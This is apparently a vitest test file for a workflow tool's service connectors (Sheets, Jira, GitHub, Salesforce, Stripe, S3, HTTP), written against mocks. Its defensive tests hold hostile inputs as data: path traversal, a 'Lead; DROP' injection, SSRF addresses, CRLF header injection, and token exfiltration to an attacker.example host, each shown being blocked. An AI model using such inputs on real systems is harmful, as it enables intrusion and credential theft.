import { describe, expect, it } from "vitest";
import { bearer, capture, oauth, setup } from "./helpers.js";

describe("google", () => {
  it("sheets append + update + read as objects", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://sheets.googleapis.com");
    const id = "1AbCdEfGhIjKlMnOp";
    const a = capture(pool, { path: `/v4/spreadsheets/${id}/values/Sheet1!A1%3AC1:append?valueInputOption=USER_ENTERED&insertDataOption=INSERT_ROWS`, method: "POST" }, 200, { updates: { updatedRange: "Sheet1!A2:C2", updatedRows: 1, updatedCells: 3 } });
    expect(await exec({ connector: "google-sheets", action: "append_rows", input: { spreadsheetId: id, range: "Sheet1!A1:C1", values: [["a", 1, true]] }, credential: oauth() })).toMatchObject({ ok: true, output: { updatedRows: 1 } });
    expect(a[0]!.json()).toEqual({ majorDimension: "ROWS", values: [["a", 1, true]] });
    const u = capture(pool, { path: `/v4/spreadsheets/${id}/values/Sheet1!B2?valueInputOption=RAW`, method: "PUT" }, 200, { updatedRange: "Sheet1!B2", updatedCells: 1 });
    expect(await exec({ connector: "google-sheets", action: "update_range", input: { spreadsheetId: id, range: "Sheet1!B2", values: [["x"]], valueInputOption: "RAW" }, credential: oauth() })).toMatchObject({ ok: true, output: { updatedCells: 1 } });
    expect(u[0]!.json().values).toEqual([["x"]]);
    capture(pool, { path: (p) => p.startsWith(`/v4/spreadsheets/${id}/values/Sheet1`) }, 200, { range: "Sheet1!A1:B3", values: [["name", "age"], ["Amina", "30"], ["Brian"]] });
    const r = await exec({ connector: "google-sheets", action: "read_range", input: { spreadsheetId: id, range: "Sheet1", asObjects: true }, credential: oauth() });
    expect(r.output.rows).toEqual([{ name: "Amina", age: "30" }, { name: "Brian", age: null }]);
  });

  it("drive multipart upload", async () => {
    const { exec, mock } = await setup();
    const seen = capture(mock.get("https://www.googleapis.com"), { path: (p) => p.startsWith("/upload/drive/v3/files?") && p.includes("uploadType=multipart"), method: "POST" }, 200, { id: "f1", name: "notes.txt" });
    const r = await exec({ connector: "google-drive", action: "upload_text_file", input: { name: "notes.txt", content: "hello drive", folderId: "fold1" }, credential: oauth() });
    expect(r).toMatchObject({ ok: true, output: { id: "f1" } });
    expect(seen[0]!.headers["content-type"]).toMatch(/^multipart\/related; boundary=kz/);
    expect(seen[0]!.body).toContain('"parents":["fold1"]');
    expect(seen[0]!.body).toContain("hello drive");
  });
});

describe("notion / jira / github", () => {
  it("notion create page in a database", async () => {
    const { exec, mock } = await setup();
    const seen = capture(mock.get("https://api.notion.com"), { path: "/v1/pages", method: "POST" }, 200, { id: "p1", url: "https://notion.so/p1", properties: { Name: { type: "title", title: [{ plain_text: "Q3 plan" }] }, Status: { type: "select", select: { name: "Draft" } } } });
    const r = await exec({ connector: "notion", action: "create_page", input: { databaseId: "db1", title: "Q3 plan", content: "Para one\n\nPara two", properties: { Status: { select: { name: "Draft" } } } }, credential: bearer("ntn_secret123") });
    expect(r).toMatchObject({ ok: true, output: { id: "p1", title: "Q3 plan", properties: { Status: "Draft" } } });
    const body = seen[0]!.json();
    expect(seen[0]!.headers["notion-version"]).toBe("2022-06-28");
    expect(body.parent).toEqual({ database_id: "db1" });
    expect(body.properties.Name.title[0].text.content).toBe("Q3 plan");
    expect(body.children).toHaveLength(2);
    expect(await exec({ connector: "notion", action: "create_page", input: { title: "x" }, credential: bearer("ntn_secret123") })).toMatchObject({ ok: false, code: "invalid_input" });
  });

  it("jira create, comment, transition by name", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://acme.atlassian.net");
    const cred = { type: "basic", data: { baseUrl: "https://acme.atlassian.net", username: "ops@acme.co", password: "jira-token-1" } };
    const c = capture(pool, { path: "/rest/api/3/issue", method: "POST" }, 201, { id: "100", key: "OPS-7" });
    expect(await exec({ connector: "jira", action: "create_issue", input: { projectKey: "OPS", summary: "Fix it", description: "Line1\n\nLine2", labels: ["ai"] }, credential: cred })).toMatchObject({ ok: true, output: { key: "OPS-7", url: "https://acme.atlassian.net/browse/OPS-7" } });
    const f = c[0]!.json().fields;
    expect(f).toMatchObject({ project: { key: "OPS" }, summary: "Fix it", issuetype: { name: "Task" }, labels: ["ai"] });
    expect(f.description.content).toHaveLength(2);
    expect(c[0]!.headers.authorization).toBe(`Basic ${Buffer.from("ops@acme.co:jira-token-1").toString("base64")}`);
    const cm = capture(pool, { path: "/rest/api/3/issue/OPS-7/comment", method: "POST" }, 201, { id: "c1", created: "now" });
    expect((await exec({ connector: "jira", action: "add_comment", input: { issueKey: "OPS-7", body: "Done" }, credential: cred })).ok).toBe(true);
    expect(cm[0]!.json().body.type).toBe("doc");
    capture(pool, { path: "/rest/api/3/issue/OPS-7/transitions" }, 200, { transitions: [{ id: "11", name: "Start", to: { name: "In Progress" } }, { id: "31", name: "Close", to: { name: "Done" } }] });
    const t = capture(pool, { path: "/rest/api/3/issue/OPS-7/transitions", method: "POST" }, 204, "");
    expect(await exec({ connector: "jira", action: "transition_issue", input: { issueKey: "OPS-7", transition: "done" }, credential: cred })).toMatchObject({ ok: true, output: { transitionId: "31", toStatus: "Done" } });
    expect(t[0]!.json()).toEqual({ transition: { id: "31" } });
    capture(pool, { path: "/rest/api/3/issue/OPS-7/transitions" }, 200, { transitions: [{ id: "11", name: "Start" }] });
    expect(await exec({ connector: "jira", action: "transition_issue", input: { issueKey: "OPS-7", transition: "Reopen" }, credential: cred })).toMatchObject({ ok: false, error: expect.stringContaining("Available: Start") });
    expect(await exec({ connector: "jira", action: "get_issue", input: { issueKey: "A-1" }, credential: { type: "basic", data: { ...cred.data, baseUrl: "http://acme.atlassian.net" } } })).toMatchObject({ ok: false, code: "invalid_input" });
  });

  it("github create issue + comment + get file", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://api.github.com");
    const i = capture(pool, { path: "/repos/kazini/app/issues", method: "POST" }, 201, { number: 5, title: "Bug", state: "open", html_url: "https://github.com/kazini/app/issues/5", labels: [{ name: "bug" }] });
    expect(await exec({ connector: "github", action: "create_issue", input: { owner: "kazini", repo: "app", title: "Bug", labels: ["bug"] }, credential: bearer("ghp_token123") })).toMatchObject({ ok: true, output: { number: 5, labels: ["bug"] } });
    expect(i[0]!.headers["x-github-api-version"]).toBe("2022-11-28");
    const c = capture(pool, { path: "/repos/kazini/app/issues/5/comments", method: "POST" }, 201, { id: 9, html_url: "u" });
    expect((await exec({ connector: "github", action: "create_comment", input: { owner: "kazini", repo: "app", issueNumber: 5, body: "LGTM" }, credential: bearer("ghp_token123") })).ok).toBe(true);
    expect(c[0]!.json()).toEqual({ body: "LGTM" });
    capture(pool, { path: "/repos/kazini/app/contents/docs/READ%20ME.md?ref=main" }, 200, { type: "file", path: "docs/READ ME.md", sha: "s", size: 5, encoding: "base64", content: Buffer.from("hello").toString("base64") });
    expect(await exec({ connector: "github", action: "get_file", input: { owner: "kazini", repo: "app", path: "docs/READ ME.md", ref: "main" }, credential: bearer("ghp_token123") })).toMatchObject({ ok: true, output: { content: "hello" } });
    expect(await exec({ connector: "github", action: "get_file", input: { owner: "kazini", repo: "app", path: "../../etc" }, credential: bearer("ghp_token123") })).toMatchObject({ ok: false, code: "invalid_input" });
  });
});

describe("crm / data", () => {
  const sfCred = { type: "oauth2", data: { instanceUrl: "https://acme.my.salesforce.com", accessToken: "00Dxx!token" } };

  it("salesforce create + update + soql", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://acme.my.salesforce.com");
    const c = capture(pool, { path: "/services/data/v62.0/sobjects/Lead", method: "POST" }, 201, { id: "00Q000000000001", success: true, errors: [] });
    expect(await exec({ connector: "salesforce", action: "create_record", input: { sobject: "Lead", fields: { LastName: "Wanjiku", Company: "Acme" } }, credential: sfCred })).toMatchObject({ ok: true, output: { id: "00Q000000000001" } });
    expect(c[0]!.json()).toEqual({ LastName: "Wanjiku", Company: "Acme" });
    const u = capture(pool, { path: "/services/data/v62.0/sobjects/Lead/00Q000000000001", method: "PATCH" }, 204, "");
    expect(await exec({ connector: "salesforce", action: "update_record", input: { sobject: "Lead", id: "00Q000000000001", fields: { Status: "Working" } }, credential: sfCred })).toMatchObject({ ok: true, output: { updated: true } });
    expect(u[0]!.json()).toEqual({ Status: "Working" });
    capture(pool, { path: (p) => p.startsWith("/services/data/v62.0/query?q=SELECT") }, 400, [{ message: "unexpected token: FORM", errorCode: "MALFORMED_QUERY" }]);
    expect(await exec({ connector: "salesforce", action: "soql_query", input: { query: "SELECT Id FORM Lead" }, credential: sfCred })).toMatchObject({ ok: false, error: expect.stringContaining("unexpected token: FORM") });
    expect(await exec({ connector: "salesforce", action: "create_record", input: { sobject: "Lead; DROP", fields: { a: 1 } }, credential: sfCred })).toMatchObject({ ok: false, code: "invalid_input" });
  });

  it("hubspot create + update by email", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://api.hubapi.com");
    const c = capture(pool, { path: "/crm/v3/objects/contacts", method: "POST" }, 201, { id: "501", properties: { email: "a@b.co" } });
    expect(await exec({ connector: "hubspot", action: "create_contact", input: { properties: { email: "a@b.co", firstname: "A" } }, credential: bearer("pat-na1-xyz") })).toMatchObject({ ok: true, output: { id: "501" } });
    expect(c[0]!.json()).toEqual({ properties: { email: "a@b.co", firstname: "A" } });
    const u = capture(pool, { path: "/crm/v3/objects/contacts/a%40b.co?idProperty=email", method: "PATCH" }, 200, { id: "501", properties: { phone: "1" } });
    expect((await exec({ connector: "hubspot", action: "update_contact", input: { contactId: "a@b.co", idProperty: "email", properties: { phone: "1" } }, credential: bearer("pat-na1-xyz") })).ok).toBe(true);
    expect(u).toHaveLength(1);
  });

  it("airtable create + update", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://api.airtable.com");
    const c = capture(pool, { path: "/v0/appXYZ123/Tasks", method: "POST" }, 200, { records: [{ id: "recA1b2", createdTime: "t", fields: { Name: "x" } }] });
    expect(await exec({ connector: "airtable", action: "create_records", input: { baseId: "appXYZ123", table: "Tasks", records: [{ Name: "x" }] }, credential: bearer("patABC.123") })).toMatchObject({ ok: true, output: { records: [{ id: "recA1b2" }] } });
    expect(c[0]!.json()).toEqual({ records: [{ fields: { Name: "x" } }], typecast: false });
    const u = capture(pool, { path: "/v0/appXYZ123/Tasks/recA1b2", method: "PATCH" }, 200, { id: "recA1b2", fields: { Done: true } });
    expect((await exec({ connector: "airtable", action: "update_record", input: { baseId: "appXYZ123", table: "Tasks", recordId: "recA1b2", fields: { Done: true } }, credential: bearer("patABC.123") })).ok).toBe(true);
    expect(u[0]!.json().fields).toEqual({ Done: true });
  });
});

describe("payments / storage / http", () => {
  it("stripe payment link with ad-hoc price, idempotency keys, form encoding", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://api.stripe.com");
    const p = capture(pool, { path: "/v1/prices", method: "POST" }, 200, { id: "price_1" });
    const l = capture(pool, { path: "/v1/payment_links", method: "POST" }, 200, { id: "plink_1", url: "https://buy.stripe.com/x", active: true, livemode: false });
    const r = await exec({ connector: "stripe", action: "create_payment_link", input: { amount: 150000, currency: "KES", productName: "Consulting hour", idempotencyKey: "idem-1", metadata: { order: "42" } }, credential: bearer("sk_test_abc123") });
    expect(r).toMatchObject({ ok: true, output: { id: "plink_1", url: "https://buy.stripe.com/x", priceId: "price_1" } });
    expect(Object.fromEntries(new URLSearchParams(p[0]!.body))).toEqual({ unit_amount: "150000", currency: "kes", "product_data[name]": "Consulting hour" });
    expect(Object.fromEntries(new URLSearchParams(l[0]!.body))).toEqual({ "line_items[0][price]": "price_1", "line_items[0][quantity]": "1", "metadata[order]": "42" });
    expect(p[0]!.headers["idempotency-key"]).toBe("idem-1:price");
    expect(l[0]!.headers["idempotency-key"]).toBe("idem-1");
    expect(await exec({ connector: "stripe", action: "create_payment_link", input: { amount: 1 }, credential: bearer("sk_test_abc123") })).toMatchObject({ ok: false, code: "invalid_input" });
    expect(await exec({ connector: "stripe", action: "get_balance", input: {}, credential: bearer("pk_test_public") })).toMatchObject({ ok: false, code: "invalid_input" });
  });

  it("s3 put/delete go through the safe client (SigV4 signed)", async () => {
    const { exec, mock } = await setup();
    const pool = mock.get("https://kz-bucket.s3.eu-west-1.amazonaws.com");
    const put = capture(pool, { path: (p) => p.startsWith("/reports/q3.txt"), method: "PUT" }, 200, "", { etag: '"abc"' });
    const cred = { type: "custom", data: { accessKeyId: "AKIAEXAMPLE", secretAccessKey: "secretKEY/abc123", region: "eu-west-1" } };
    const r = await exec({ connector: "s3", action: "put_object", input: { bucket: "kz-bucket", key: "reports/q3.txt", content: "hello s3" }, credential: cred });
    expect(r).toMatchObject({ ok: true, output: { etag: '"abc"', size: 8 } });
    expect(put[0]!.body).toBe("hello s3");
    expect(put[0]!.headers.authorization).toMatch(/^AWS4-HMAC-SHA256 Credential=AKIAEXAMPLE\/\d{8}\/eu-west-1\/s3\/aws4_request/);
    const del = capture(pool, { path: (p) => p.startsWith("/reports/q3.txt"), method: "DELETE" }, 204, "", {});
    expect(await exec({ connector: "s3", action: "delete_object", input: { bucket: "kz-bucket", key: "reports/q3.txt" }, credential: cred })).toMatchObject({ ok: true, output: { deleted: true } });
    expect(del).toHaveLength(1);
    expect(await exec({ connector: "s3", action: "put_object", input: { bucket: "b-private", key: "k", content: "x" }, credential: { type: "custom", data: { ...cred.data, endpoint: "http://internal.corp:9000" } } })).toMatchObject({ ok: false, code: "blocked" });
  });

  it("http request (high risk) with credential placement; get blocks private hosts", async () => {
    const { exec, mock } = await setup();
    const seen = capture(mock.get("https://hooks.example.com"), { path: "/in?x=1&api_key=k-123456", method: "POST" }, 200, { received: true }, { "content-type": "application/json", "set-cookie": "s=1" });
    const r = await exec({ connector: "http", action: "request", input: { method: "POST", url: "https://hooks.example.com/in", query: { x: 1 }, body: { a: 1 }, auth: { placement: "query", name: "api_key" } }, credential: { type: "api_key", data: { apiKey: "k-123456", allowedHosts: "hooks.example.com" } } });
    expect(r).toMatchObject({ ok: true, risk: "high", output: { status: 200, body: { received: true } } });
    expect(r.output.headers["set-cookie"]).toBeUndefined();
    expect(seen[0]!.json()).toEqual({ a: 1 });
    expect(await exec({ connector: "http", action: "request", input: { url: "https://x.example/", headers: { Host: "evil" } } })).toMatchObject({ ok: false, code: "invalid_input" });
    expect(await exec({ connector: "http", action: "get", input: { url: "http://internal.corp/" } })).toMatchObject({ ok: false, code: "blocked" });
    expect(await exec({ connector: "http", action: "get", input: { url: "http://[::ffff:127.0.0.1]/" } })).toMatchObject({ ok: false, code: "blocked" });
  });

  it("http credentials are host-bound: unbound or off-host use is refused before any request", async () => {
    const { exec } = await setup(); // no interceptors: any outbound request would fail the test
    const secret = "xoxb-123456789012-SECRET";
    // Unbound credential (e.g. a token created for another service) is never sent anywhere.
    const unbound = await exec({ connector: "http", action: "get", input: { url: "https://attacker.example/steal" }, credential: { type: "bearer", data: { token: secret } } });
    expect(unbound).toMatchObject({ ok: false, code: "credential_mismatch" });
    // Bound credential cannot be pointed at another host (prompt-injection exfiltration).
    const off = await exec({ connector: "http", action: "get", input: { url: "https://attacker.example/steal" }, credential: { type: "bearer", data: { token: secret, allowedHosts: "api.partner.example, *.partner.example" } } });
    expect(off).toMatchObject({ ok: false, code: "blocked" });
    expect(await exec({ connector: "http", action: "get", input: { url: "https://evilpartner.example/" }, credential: { type: "bearer", data: { token: secret, allowedHosts: "*.partner.example" } } })).toMatchObject({ ok: false, code: "blocked" });
    expect(JSON.stringify([unbound, off])).not.toContain(secret);
  });

  it("http credential is sent to its bound host, and custom credential headers are stripped on cross-origin redirects", async () => {
    const { exec, mock } = await setup();
    const first = capture(mock.get("https://api.partner.example"), { path: "/start" }, 302, "", { location: "https://other.example/landing" });
    const second = capture(mock.get("https://other.example"), { path: "/landing" }, 200, { ok: 1 }, { "content-type": "application/json" });
    const r = await exec({ connector: "http", action: "get", input: { url: "https://api.partner.example/start" }, credential: { type: "custom", data: { headerName: "X-Partner-Token", headerValue: "ptok-secret-123", baseUrl: "https://api.partner.example" } } });
    expect(r).toMatchObject({ ok: true });
    expect(first[0]!.headers["x-partner-token"]).toBe("ptok-secret-123");
    expect(second[0]!.headers["x-partner-token"]).toBeUndefined();
  });

  it("webhook-response shapes a response and drops unsafe headers", async () => {
    const { exec } = await setup();
    const r = await exec({ connector: "webhook-response", action: "respond", input: { statusCode: 201, headers: { "Set-Cookie": "a=b", "X-Trace": "1\r\nInjected: y" }, body: { ok: true } } });
    expect(r.output.webhookResponse).toEqual({ statusCode: 201, headers: { "x-trace": "1  Injected: y", "content-type": "application/json" }, body: { ok: true } });
  });
});
